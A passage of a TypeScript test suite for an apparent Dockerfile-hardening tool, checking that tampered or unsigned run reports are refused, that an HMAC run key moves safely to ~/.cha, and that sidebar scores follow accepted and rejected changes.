  await apply(root, { deep: 'accepted', run: id } as any);
  const f = path.join(root, '.cha', 'runs', id, 'report.json'), j = JSON.parse(fs.readFileSync(f, 'utf8'));
  j.winner.proposed = FORGED.proposed;
  fs.writeFileSync(f, JSON.stringify(j));
  // The attacker also edits the record: its keyless hash is easy to recompute.
  const recFile = recordPath(root, DF), rec = JSON.parse(fs.readFileSync(recFile, 'utf8'));
  rec.deep.hash = textHash(JSON.stringify([j.understand.dockerfileText, j.winner, j.owner ?? null, j.writable ?? null, j.understand.image?.user ?? 'root']));
  fs.writeFileSync(recFile, JSON.stringify(rec));
  for (const change of [{ key: 'python-env', decision: 'accepted' }, { deep: 'rejected' }] as Change[]) {
    const r = await decideAndRebuild(root, DF, disk(root), change).catch(e => e as Error);
    assert.ok(r instanceof Error || ('text' in r && !r.text.includes('evil')), JSON.stringify(change));
  }
});

test('a run changed after it was accepted is never used again', async () => {
  const root = project();
  const id = '2026-12-01T00-00-00-000Z';
  deepRun(root, id, await slimWinner(root));
  await apply(root, { deep: 'accepted' });
  const f = path.join(root, '.cha', 'runs', id, 'report.json'), j = JSON.parse(fs.readFileSync(f, 'utf8'));
  j.winner.proposed = FORGED.proposed;
  fs.writeFileSync(f, JSON.stringify(j));
  await assert.rejects(status(root, DF, disk(root)), /changed/);
  const r = await decideAndRebuild(root, DF, disk(root), { deep: 'rejected' });
  assert.ok(!('mismatch' in r) && !r.text.includes('evil'), 'it can still be rejected');
});

test('an accepted run the record holds no signature for is refused; Reject still works', async () => {
  const root = project();
  const w = await slimWinner(root);
  unsignedRun(root, '2026-11-01T00-00-00-000Z', { ...w, proposed: FORGED.proposed });
  await apply(root, { key: 'python-env', decision: 'rejected' });
  const rec = load(root, DF)!;
  save(root, { ...rec, deep: { run: '2026-11-01T00-00-00-000Z', recipe: 'whole', decision: 'accepted', parts: {}, verified: true } });
  await assert.rejects(status(root, DF, disk(root)), /cannot confirm|changed/);
  await assert.rejects(decideAndRebuild(root, DF, disk(root), { key: 'python-env', decision: 'accepted' }));
  const r = await decideAndRebuild(root, DF, disk(root), { deep: 'rejected' });
  assert.ok(!('mismatch' in r) && !r.text.includes('evil'));
});

test('the run key lives in ~/.cha, outside the scan cache; an older key in the scan cache is moved there', () => {
  const before = cacheDir(), home = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-home-')), cache = path.join(home, 'scan-cache');
  try {
    setCacheDir(cache);
    fs.mkdirSync(cache);
    const old = Buffer.alloc(32, 7);
    fs.writeFileSync(path.join(cache, 'run-key'), old);
    const proof = runProof('r1', { understand: {} });
    assert.ok(!fs.existsSync(path.join(cache, 'run-key')), 'moved out of the scan cache');
    assert.deepEqual(fs.readFileSync(path.join(home, 'run-key')), old, 'the same key, so runs signed before still check');
    assert.equal(runProof('r1', { understand: {} }), proof);
    // A new machine: the key is made in ~/.cha.
    const fresh = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-home-'));
    setCacheDir(path.join(fresh, 'scan-cache'));
    runProof('r1', { understand: {} });
    assert.ok(fs.existsSync(path.join(fresh, 'run-key')) && !fs.existsSync(path.join(fresh, 'scan-cache', 'run-key')));
  } finally { setCacheDir(before); }
});

test('the sidebar parses each report.json once while it is unchanged, and never another Dockerfile\'s', async () => {
  const root = project();
  deepRun(root, '2026-12-01T00-00-00-000Z', await slimWinner(root));
  // A newer run of another Dockerfile: its understand.json says so, so its report is never parsed.
  const other = path.join(root, '.cha', 'runs', '2026-12-02T00-00-00-000Z');
  fs.mkdirSync(other, { recursive: true });
  fs.writeFileSync(path.join(other, 'understand.json'), JSON.stringify({ dockerfile: 'web/Dockerfile', when: '2026-12-02T00:00:00Z' }));
  fs.writeFileSync(path.join(other, 'report.json'), JSON.stringify({ understand: { dockerfilePath: path.join(root, 'web', 'Dockerfile') } }));
  const spy = mock.method(fs, 'readFileSync');
  try {
    for (let n = 0; n < 3; n++) assert.ok((await status(root, DF, disk(root))).items.some(i => i.key === 'deep'));
    const reports = spy.mock.calls.map(c => String(c.arguments[0])).filter(f => f.endsWith('report.json'));
    assert.deepEqual(reports, [path.join(root, '.cha', 'runs', '2026-12-01T00-00-00-000Z', 'report.json')]);
  } finally { spy.mock.restore(); }
  // A changed report is read again (and checked again).
  fs.writeFileSync(path.join(root, '.cha', 'runs', '2026-12-01T00-00-00-000Z', 'report.json'), '{}');
  assert.ok(!(await status(root, DF, disk(root))).items.some(i => i.key === 'deep'));
});

test('status gives the Quick score of the file it shows (the sidebar needs no second Quick run)', async () => {
  const root = project();
  const st = await status(root, DF, disk(root));
  const [o] = await overview(root);
  assert.equal(typeof st.score, 'number');
  assert.equal(st.score, o.score);
});

test('I-1: the sidebar score follows the decisions: an accepted change raises it, rejecting it brings it back', async () => {
  const root = project();
  const before = (await status(root, DF, disk(root))).score!;
  await apply(root, { key: 'non-root', decision: 'accepted' });
  const accepted = (await status(root, DF, disk(root))).score!;
  assert.ok(accepted > before, `${accepted} > ${before}`);
  await apply(root, { key: 'non-root', decision: 'rejected' });
  assert.equal((await status(root, DF, disk(root))).score, before);
});

test('run-key move without hard links, or when the old copy cannot be removed: the key is kept and nothing throws', () => {
  const before = cacheDir(), eperm = () => { throw Object.assign(new Error('EPERM'), { code: 'EPERM' }); };
  const setup = () => {
    const home = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-home-')), cache = path.join(home, 'scan-cache');
    fs.mkdirSync(cache);
    fs.writeFileSync(path.join(cache, 'run-key'), Buffer.alloc(32, 9));
    setCacheDir(cache);
    return { home, cache };
  };
  const expected = createHmac('sha256', Buffer.alloc(32, 9)).update(JSON.stringify(['r1', null, null, null, null, null, null])).digest('hex');
  try {
    // No hard links and no move (FAT, a locked file, some network drives): the key is copied into place, the old copy removed.
    let s = setup(), link = mock.method(fs, 'linkSync', eperm), mv = mock.method(fs, 'renameSync', eperm);
    try { assert.equal(runProof('r1', { understand: {} }), expected); } finally { link.mock.restore(); mv.mock.restore(); }
    assert.deepEqual(fs.readFileSync(path.join(s.home, 'run-key')), Buffer.alloc(32, 9));
    assert.ok(!fs.existsSync(path.join(s.cache, 'run-key')));
    // Linked, but the old copy cannot be removed (in use): the key at ~/.cha is used, the old copy only stays behind.
    s = setup();
    const rm = mock.method(fs, 'rmSync', eperm);
    try { assert.equal(runProof('r1', { understand: {} }), expected); } finally { rm.mock.restore(); }
    assert.deepEqual(fs.readFileSync(path.join(s.home, 'run-key')), Buffer.alloc(32, 9));
  } finally { setCacheDir(before); }
});

test('M-4: a run read while the key was unreadable is not kept as unconfirmed', async () => {
  const root = project();
  deepRun(root, '2026-12-03T00-00-00-000Z', await slimWinner(root));
  const keyFile = path.join(path.dirname(cacheDir()), 'run-key');
  fs.renameSync(keyFile, keyFile + '.bak');
  fs.mkdirSync(keyFile);   // unreadable for a moment (EISDIR)
  try {
    const row = (await status(root, DF, disk(root))).items.find(i => i.key === 'deep');
    assert.equal(row?.unproven, true);
  } finally { fs.rmdirSync(keyFile); fs.renameSync(keyFile + '.bak', keyFile); }
  assert.equal((await status(root, DF, disk(root))).items.find(i => i.key === 'deep')?.unproven, undefined, 'checked again once the key reads');
});
